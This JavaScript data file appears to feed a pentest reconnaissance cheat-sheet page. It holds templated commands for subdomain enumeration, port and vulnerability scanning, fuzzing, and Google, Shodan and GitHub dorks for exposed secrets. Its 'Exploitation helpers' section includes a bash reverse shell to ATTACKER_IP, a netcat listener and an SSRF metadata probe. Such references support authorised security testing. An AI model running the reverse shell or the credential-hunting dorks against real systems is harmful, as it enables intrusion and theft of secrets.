// Command templates with {{variable}} placeholders.
// Substituted at render-time. Variables shared across commands keep a single
// input field at the top of the page.

export const RECON_VARIABLES = [
  { id: 'domain',  label: 'Domínio',      placeholder: 'example.com',       default: 'example.com' },
  { id: 'company', label: 'Empresa/Org',  placeholder: 'Acme Corp',          default: 'Acme Corp' },
  { id: 'url',     label: 'URL completa', placeholder: 'https://example.com', default: 'https://example.com' },
  { id: 'host',    label: 'Host/IP',      placeholder: '203.0.113.10',        default: '203.0.113.10' },
  { id: 'port',    label: 'Porta',        placeholder: '443',                  default: '443' },
  { id: 'wordlist',label: 'Wordlist',     placeholder: '/usr/share/seclists/...', default: '/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt' },
  { id: 'output',  label: 'Pasta de saída', placeholder: './recon',           default: './recon' }
]

export const RECON_GROUPS = [
  {
    id: 'subdomain',
    title: 'Subdomain Enumeration',
    items: [
      { name: 'subfinder', desc: 'Discovery passivo rápido', cmd: 'subfinder -d {{domain}} -all -recursive -o {{output}}/subs.txt' },
      { name: 'amass passivo', desc: 'Amass apenas com fontes passivas', cmd: 'amass enum -passive -d {{domain}} -o {{output}}/amass-passive.txt' },
      { name: 'assetfinder', desc: 'Tool simples e rápida', cmd: 'assetfinder --subs-only {{domain}} | tee {{output}}/assetfinder.txt' },
      { name: 'crt.sh', desc: 'Certificate transparency', cmd: 'curl -s "https://crt.sh/?q=%25.{{domain}}&output=json" | jq -r ".[].name_value" | sed "s/\\*\\.//g" | sort -u' },
      { name: 'github-subdomains', desc: 'Subdomains via GitHub', cmd: 'github-subdomains -d {{domain}} -t $GITHUB_TOKEN -o {{output}}/gh-subs.txt' },
      { name: 'chaos (PD)', desc: 'API ProjectDiscovery Chaos', cmd: 'chaos -d {{domain}} -o {{output}}/chaos.txt' },
      { name: 'merge & dedup', desc: 'Combinar e remover duplicatas', cmd: 'cat {{output}}/*.txt | sort -u > {{output}}/all-subs.txt' }
    ]
  },
  {
    id: 'dns-prob',
    title: 'DNS & HTTP Probing',
    items: [
      { name: 'dnsx (resolve)', desc: 'Resolver subdomains', cmd: 'dnsx -l {{output}}/all-subs.txt -resp -a -aaaa -cname -o {{output}}/resolved.txt' },
      { name: 'massdns', desc: 'Resolução em massa com resolvers', cmd: 'massdns -r resolvers.txt -t A -o S -w {{output}}/massdns.txt {{output}}/all-subs.txt' },
      { name: 'httpx', desc: 'Probing HTTP', cmd: 'httpx -l {{output}}/all-subs.txt -title -tech-detect -status-code -ip -follow-redirects -o {{output}}/httpx.txt' },
      { name: 'httpx CDN-aware', desc: 'Incluir info de CDN', cmd: 'httpx -l {{output}}/all-subs.txt -cdn -threads 100 -o {{output}}/httpx-cdn.txt' },
      { name: 'aquatone screenshots', desc: 'Screenshots de todos hosts', cmd: 'cat {{output}}/httpx.txt | aquatone -out {{output}}/aquatone' },
      { name: 'gowitness', desc: 'Alternativa moderna ao aquatone', cmd: 'gowitness file -f {{output}}/httpx.txt --screenshot-path {{output}}/screenshots' }
    ]
  },
  {
    id: 'portscan',
    title: 'Port Scanning',
    items: [
      { name: 'nmap top1000', desc: 'Scan rápido top portas', cmd: 'nmap -sS -T4 --top-ports 1000 {{host}} -oA {{output}}/nmap-top' },
      { name: 'nmap all ports', desc: 'Full TCP scan', cmd: 'nmap -p- -sS --min-rate 5000 -T4 {{host}} -oA {{output}}/nmap-full' },
      { name: 'nmap service+scripts', desc: 'Detecção de versão + NSE', cmd: 'nmap -sV -sC -p 80,443,8080,8443 {{host}} -oA {{output}}/nmap-srv' },
      { name: 'nmap vuln scripts', desc: 'NSE vulnerability', cmd: 'nmap -sV --script="vuln" {{host}} -oA {{output}}/nmap-vuln' },
      { name: 'naabu', desc: 'Port scan moderno e rápido', cmd: 'naabu -host {{host}} -top-ports 1000 -nmap-cli "nmap -sV -sC" -o {{output}}/naabu.txt' },
      { name: 'masscan all', desc: 'Scan massivo', cmd: 'masscan {{host}}/24 -p1-65535 --rate=10000 -oG {{output}}/masscan.txt' }
    ]
  },
  {
    id: 'web-discovery',
    title: 'Web Content Discovery',
    items: [
      { name: 'ffuf directories', desc: 'Fuzzing de diretórios', cmd: 'ffuf -u {{url}}/FUZZ -w {{wordlist}} -mc 200,204,301,302,307,401,403 -fs 0 -o {{output}}/ffuf-dirs.json -of json' },
      { name: 'ffuf VHosts', desc: 'Virtual host discovery', cmd: 'ffuf -u {{url}}/ -H "Host: FUZZ.{{domain}}" -w {{wordlist}} -fs 4242' },
      { name: 'ffuf params', desc: 'Parameter fuzzing GET', cmd: 'ffuf -u "{{url}}/?FUZZ=test" -w params.txt -fs 4242' },
      { name: 'feroxbuster recursivo', desc: 'Brute force recursivo', cmd: 'feroxbuster -u {{url}} -w {{wordlist}} -d 3 -t 50 -o {{output}}/ferox.txt' },
      { name: 'gobuster dir', desc: 'Gobuster padrão', cmd: 'gobuster dir -u {{url}} -w {{wordlist}} -t 50 -o {{output}}/gobuster.txt' },
      { name: 'dirsearch', desc: 'Dirsearch com extensões', cmd: 'dirsearch -u {{url}} -e php,asp,aspx,jsp,html,js,json -o {{output}}/dirsearch.txt' }
    ]
  },
  {
    id: 'param-discovery',
    title: 'Parameter Discovery',
    items: [
      { name: 'arjun GET', desc: 'Descoberta de parâmetros GET', cmd: 'arjun -u {{url}} -m GET -o {{output}}/arjun-get.json' },
      { name: 'arjun POST', desc: 'Descoberta de parâmetros POST', cmd: 'arjun -u {{url}} -m POST -o {{output}}/arjun-post.json' },
      { name: 'arjun JSON', desc: 'Parâmetros em corpo JSON', cmd: 'arjun -u {{url}} -m JSON -o {{output}}/arjun-json.json' },
      { name: 'arjun multithread', desc: 'Arjun com mais threads e wordlist customizada', cmd: 'arjun -u {{url}} -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -t 10 -o {{output}}/arjun-custom.json' },
      { name: 'x8 (Rust)', desc: 'Alternativa rápida ao Arjun em Rust', cmd: 'x8 -u "{{url}}/?%s" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -o {{output}}/x8.txt' },
      { name: 'paramspider crawl', desc: 'Extrair parâmetros do Wayback Machine', cmd: 'paramspider -d {{domain}} -l high -o {{output}}/paramspider.txt' },
      { name: 'gau + grep params', desc: 'Extrair parâmetros únicos de URLs arquivadas', cmd: 'gau {{domain}} | grep "?" | sed "s/=.*/=/" | sort -u > {{output}}/gau-params.txt' },
      { name: 'waybackurls', desc: 'URLs com parâmetros do Wayback', cmd: 'waybackurls {{domain}} | grep "?" | sort -u > {{output}}/wb-params.txt' },
    ]
  },
  {
    id: 'crawling',
    title: 'Crawling & URL Extraction',
    items: [
      { name: 'katana', desc: 'Crawler moderno (PD)', cmd: 'katana -u {{url}} -d 5 -jc -kf all -o {{output}}/katana.txt' },
      { name: 'gospider', desc: 'Crawler para JS/forms', cmd: 'gospider -s {{url}} -d 5 -c 10 -o {{output}}/gospider' },
      { name: 'gau', desc: 'URLs do Wayback/CommonCrawl/AlienVault', cmd: 'gau {{domain}} --o {{output}}/gau.txt' },
      { name: 'waymore', desc: 'Wayback + outras fontes', cmd: 'waymore -i {{domain}} -mode U -oU {{output}}/waymore.txt' },
      { name: 'paramspider', desc: 'Extrair parâmetros únicos', cmd: 'paramspider -d {{domain}} -o {{output}}/params.txt' },
      { name: 'subjs', desc: 'Extrair arquivos JS', cmd: 'cat {{output}}/httpx.txt | subjs | sort -u > {{output}}/js.txt' }
    ]
  },
  {
    id: 'vuln-scan',
    title: 'Vulnerability Scanning',
    items: [
      { name: 'nuclei completo', desc: 'Todos templates default', cmd: 'nuclei -l {{output}}/httpx.txt -o {{output}}/nuclei.txt' },
      { name: 'nuclei tagged', desc: 'Apenas tags específicas', cmd: 'nuclei -l {{output}}/httpx.txt -tags cve,exposure,misconfig -o {{output}}/nuclei-tagged.txt' },
      { name: 'nuclei severidade', desc: 'Critical/High apenas', cmd: 'nuclei -l {{output}}/httpx.txt -severity critical,high -o {{output}}/nuclei-high.txt' },
      { name: 'nikto', desc: 'Scanner clássico', cmd: 'nikto -h {{url}} -o {{output}}/nikto.txt' },
      { name: 'wpscan', desc: 'WordPress', cmd: 'wpscan --url {{url}} --enumerate vp,vt,u --api-token $WPSCAN_TOKEN' },
      { name: 'sqlmap', desc: 'SQL injection automático (cuidado)', cmd: 'sqlmap -u "{{url}}/?id=1" --batch --random-agent --level=3 --risk=2 --dbs' }
    ]
  },
  {
    id: 'specific',
    title: 'Targeted Tools',
    items: [
      { name: 'subjack (takeover)', desc: 'Detectar subdomain takeover', cmd: 'subjack -w {{output}}/all-subs.txt -t 100 -timeout 30 -ssl -c fingerprints.json -v' },
      { name: 'tlsx', desc: 'Inspeção TLS', cmd: 'tlsx -l {{output}}/all-subs.txt -san -cn -o {{output}}/tls.txt' },
      { name: 's3-buckets', desc: 'Hunting buckets S3', cmd: 's3scanner scan -f buckets.txt' },
      { name: 'trufflehog (Git)', desc: 'Secrets em repositório', cmd: 'trufflehog git https://github.com/org/repo --json' },
      { name: 'corsy', desc: 'CORS misconfig scanner', cmd: 'python3 corsy.py -i {{output}}/httpx.txt -t 40' },
      { name: 'kiterunner (API)', desc: 'API endpoint discovery', cmd: 'kr scan {{url}} -w routes-large.kite -j 100' },
      { name: 'jaeles', desc: 'Active vuln scanner', cmd: 'jaeles scan -s ~/.jaeles/community-signatures -u {{url}}' }
    ]
  },
  {
    id: 'exploitation',
    title: 'Exploitation helpers',
    items: [
      { name: 'curl verbose probe', desc: 'Inspecionar request/response', cmd: 'curl -sk -i -X GET "{{url}}" -H "User-Agent: Mozilla/5.0" -H "X-Forwarded-For: 127.0.0.1"' },
      { name: 'curl SSRF probe', desc: 'Header injection + Host bypass', cmd: 'curl -sk -i "{{url}}" -H "Host: 169.254.169.254" -H "X-Forwarded-Host: evil.com"' },
      { name: 'ssrf-king (interactsh)', desc: 'Iniciar collaborator', cmd: 'interactsh-client -v' },
      { name: 'reverse shell (bash)', desc: 'TCP reverse shell', cmd: "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'" },
      { name: 'listener (nc)', desc: 'Catch reverse shell', cmd: 'nc -lvnp 4444' },
      { name: 'python http server', desc: 'Servir arquivos rapidamente', cmd: 'python3 -m http.server 8000' }
    ]
  },

  // ── Google Dorks ────────────────────────────────────────────────────────────
  {
    id: 'dorks-discovery',
    title: 'Google Dorks — Discovery',
    items: [
      { name: 'site principal', desc: 'Índice do domínio no Google', cmd: 'site:{{domain}}' },
      { name: 'sem www', desc: 'Subdomínios exceto www', cmd: 'site:{{domain}} -www' },
      { name: 'painéis admin', desc: 'Páginas de administração', cmd: 'site:{{domain}} inurl:admin OR inurl:administrator OR inurl:dashboard OR inurl:cpanel' },
      { name: 'login pages', desc: 'Páginas de autenticação', cmd: 'site:{{domain}} inurl:login OR inurl:signin OR inurl:auth OR inurl:sso' },
      { name: 'APIs e endpoints', desc: 'Rotas de API expostas', cmd: 'site:{{domain}} inurl:api OR inurl:v1 OR inurl:v2 OR inurl:graphql OR inurl:rest' },
      { name: 'documentação', desc: 'Swagger, Redoc, OpenAPI', cmd: 'site:{{domain}} inurl:swagger OR inurl:openapi OR inurl:redoc OR inurl:api-docs' },
      { name: 'portais internos', desc: 'Portais e intranets', cmd: 'site:{{domain}} inurl:portal OR inurl:intranet OR inurl:internal' },
      { name: 'index of', desc: 'Directory listing', cmd: 'site:{{domain}} intitle:"index of /" OR intitle:"directory listing"' },
      { name: 'redirect params', desc: 'Parâmetros de redirecionamento (Open Redirect)', cmd: 'site:{{domain}} inurl:redirect= OR inurl:return= OR inurl:next= OR inurl:url= OR inurl:goto=' },
      { name: 'IDs em GET', desc: 'Parâmetros de ID suspeitos (SQLi/IDOR)', cmd: 'site:{{domain}} inurl:.php?id= OR inurl:?page= OR inurl:?user= OR inurl:?item=' },
      { name: 'subdomínios por cert', desc: 'Subdomínios indexados via certificado', cmd: 'site:*.{{domain}}' },
      { name: 'upload/download', desc: 'Funcionalidades de upload', cmd: 'site:{{domain}} inurl:upload OR inurl:download OR inurl:attach OR inurl:file=' },
    ]
  },
  {
    id: 'dorks-sensitive',
    title: 'Google Dorks — Arquivos Sensíveis',
    items: [
      { name: 'PDFs e documentos', desc: 'Documentos públicos', cmd: 'site:{{domain}} filetype:pdf OR filetype:docx OR filetype:xlsx' },
      { name: 'arquivos de config', desc: 'Configurações expostas', cmd: 'site:{{domain}} filetype:env OR filetype:cfg OR filetype:conf OR filetype:ini' },
      { name: 'backups', desc: 'Arquivos de backup/dump', cmd: 'site:{{domain}} filetype:bak OR filetype:backup OR filetype:sql OR filetype:dump' },
      { name: 'logs', desc: 'Arquivos de log acessíveis', cmd: 'site:{{domain}} filetype:log OR filetype:txt inurl:log' },
      { name: 'credenciais no texto', desc: 'Credenciais expostas em páginas', cmd: 'site:{{domain}} intext:"password" OR intext:"passwd" OR intext:"api_key" OR intext:"secret"' },
      { name: 'chaves de API', desc: 'API keys e tokens', cmd: 'site:{{domain}} intext:"api_key" OR intext:"apikey" OR intext:"access_token" OR intext:"bearer"' },
      { name: 'AWS credentials', desc: 'Credenciais AWS expostas', cmd: 'site:{{domain}} intext:"AKIA" OR intext:"aws_access_key" OR intext:"aws_secret_key"' },
      { name: 'erros de aplicação', desc: 'Stack traces e erros expostos', cmd: 'site:{{domain}} intext:"stack trace" OR intext:"error on line" OR intext:"fatal error" OR intext:"syntax error"' },
      { name: 'phpinfo', desc: 'PHP info exposto', cmd: 'site:{{domain}} intext:"phpinfo()" OR intitle:"PHP Version" OR inurl:phpinfo.php' },
      { name: 'git exposto', desc: 'Repositório .git acessível', cmd: 'site:{{domain}} inurl:"/.git" OR inurl:"/.git/config"' },
      { name: 'wp-config', desc: 'Config WordPress exposta', cmd: 'site:{{domain}} inurl:wp-config.php OR inurl:wp-config.txt' },
      { name: 'DB strings', desc: 'Strings de conexão de banco', cmd: 'site:{{domain}} intext:"DB_PASSWORD" OR intext:"DB_HOST" OR intext:"DATABASE_URL" OR intext:"connection string"' },
    ]
  },
  {
    id: 'dorks-tech',
    title: 'Google Dorks — Tecnologia / CMS',
    items: [
      { name: 'WordPress', desc: 'Detectar WordPress', cmd: 'site:{{domain}} inurl:wp-content OR inurl:wp-includes OR intext:"Powered by WordPress"' },
      { name: 'WordPress login', desc: 'Painel WP-Admin', cmd: 'site:{{domain}} inurl:wp-login.php OR inurl:wp-admin' },
      { name: 'WordPress plugins vuln', desc: 'Plugins WordPress indexados', cmd: 'site:{{domain}} inurl:wp-content/plugins/' },
      { name: 'Drupal / Joomla', desc: 'CMS alternativos', cmd: 'site:{{domain}} "Drupal" OR "Joomla" OR inurl:administrator/index.php' },
      { name: 'Spring Boot Actuator', desc: 'Endpoints Actuator expostos', cmd: 'site:{{domain}} inurl:/actuator OR inurl:/actuator/env OR inurl:/actuator/heapdump' },
      { name: 'Laravel debug', desc: 'Debug mode Laravel ativo', cmd: 'site:{{domain}} intext:"Laravel" intext:"APP_DEBUG" OR intitle:"Whoops!" intext:"{{domain}}"' },
      { name: 'Django / Python', desc: 'Debug Django exposto', cmd: 'site:{{domain}} intext:"Django" intext:"DebugToolbar" OR intext:"Traceback (most recent call"' },
      { name: 'Kibana', desc: 'Painel Kibana exposto', cmd: 'site:{{domain}} inurl:kibana OR intitle:"Kibana"' },
      { name: 'Jenkins', desc: 'Painel CI/CD Jenkins', cmd: 'site:{{domain}} inurl:jenkins OR intitle:"Dashboard [Jenkins]"' },
      { name: 'Jira / Confluence', desc: 'Ferramentas Atlassian', cmd: 'site:{{domain}} inurl:jira OR inurl:confluence OR intitle:"Jira"' },
      { name: 'Grafana', desc: 'Dashboard Grafana', cmd: 'site:{{domain}} inurl:grafana OR intitle:"Grafana"' },
      { name: 'Elasticsearch exposto', desc: 'Elasticsearch acessível', cmd: 'site:{{domain}} intitle:"Elasticsearch" OR inurl:/_cat/indices OR inurl:/_nodes' },
    ]
  },
  {
    id: 'dorks-shodan',
    title: 'Shodan Dorks',
    items: [
      { name: 'hostname básico', desc: 'Todos os hosts do domínio', cmd: 'hostname:{{domain}}' },
      { name: 'painel de admin', desc: 'Títulos de painel de admin', cmd: 'hostname:{{domain}} http.title:"Dashboard" OR http.title:"Admin"' },
      { name: 'porta 8080', desc: 'Serviços em porta alternativa', cmd: 'hostname:{{domain}} port:8080' },
      { name: 'porta 8443', desc: 'HTTPS alternativo', cmd: 'hostname:{{domain}} port:8443' },
      { name: 'MongoDB exposto', desc: 'MongoDB sem autenticação', cmd: 'hostname:{{domain}} port:27017 MongoDB' },
      { name: 'Redis exposto', desc: 'Redis sem autenticação', cmd: 'hostname:{{domain}} port:6379 Redis' },
      { name: 'Elasticsearch', desc: 'Elasticsearch sem auth', cmd: 'hostname:{{domain}} port:9200 Elasticsearch' },
      { name: 'SSL por domínio', desc: 'Hosts por Common Name do cert', cmd: 'ssl.cert.subject.cn:"{{domain}}"' },
      { name: 'org + país', desc: 'Infraestrutura por organização', cmd: 'org:"{{company}}" country:BR' },
      { name: 'org + SSH', desc: 'SSH exposto na infra', cmd: 'org:"{{company}}" port:22' },
      { name: 'org + HTTP 200', desc: 'Servidores web ativos', cmd: 'org:"{{company}}" http.status:200' },
      { name: 'panéis FTP/Telnet', desc: 'Serviços legados expostos', cmd: 'org:"{{company}}" port:21 OR port:23' },
    ]
  },
  {
    id: 'dorks-github',
    title: 'GitHub Dorks',
    items: [
      { name: 'passwords no GitHub', desc: 'Credenciais de domínio em repos', cmd: 'site:github.com "{{domain}}" password OR passwd OR secret OR credential' },
      { name: 'API keys', desc: 'Chaves de API expostas', cmd: 'site:github.com "{{domain}}" api_key OR apikey OR "api-key" OR access_token' },
      { name: 'chaves privadas', desc: 'Chaves RSA/PEM em repos públicos', cmd: 'site:github.com "{{domain}}" "BEGIN RSA PRIVATE KEY" OR "BEGIN EC PRIVATE KEY" OR "BEGIN PGP PRIVATE KEY"' },
      { name: 'tokens', desc: 'Tokens de acesso expostos', cmd: 'site:github.com "{{domain}}" token OR "Authorization:" OR "Bearer"' },
      { name: '.env em repos', desc: 'Arquivos .env da organização', cmd: 'site:github.com org:{{company}} filename:.env' },
      { name: 'config.php', desc: 'Arquivos PHP de configuração', cmd: 'site:github.com org:{{company}} filename:config.php DB_PASSWORD OR DB_HOST' },
      { name: 'secrets.yml', desc: 'Arquivos de segredos Rails/YAML', cmd: 'site:github.com org:{{company}} filename:secrets.yml OR filename:database.yml' },
      { name: 'cloud credentials', desc: 'Credenciais AWS/GCP/Azure', cmd: 'site:github.com org:{{company}} "AKIA" OR "aws_secret" OR "client_secret" OR "AZURE_CLIENT"' },
      { name: 'conexão DB', desc: 'Strings de conexão a banco', cmd: 'site:github.com org:{{company}} "postgresql://" OR "mysql://" OR "mongodb://" OR "redis://"' },
      { name: 'CI/CD secrets', desc: 'Secrets em workflows GitHub Actions', cmd: 'site:github.com org:{{company}} filename:.github/workflows secret OR password OR key' },
      { name: 'SSH keys', desc: 'Chaves SSH em arquivos de config', cmd: 'site:github.com org:{{company}} filename:id_rsa OR filename:id_ed25519' },
      { name: 'Dockerfiles com creds', desc: 'Credenciais hardcoded em Dockerfiles', cmd: 'site:github.com org:{{company}} filename:Dockerfile ENV password OR secret OR key' },
    ]
  }
]
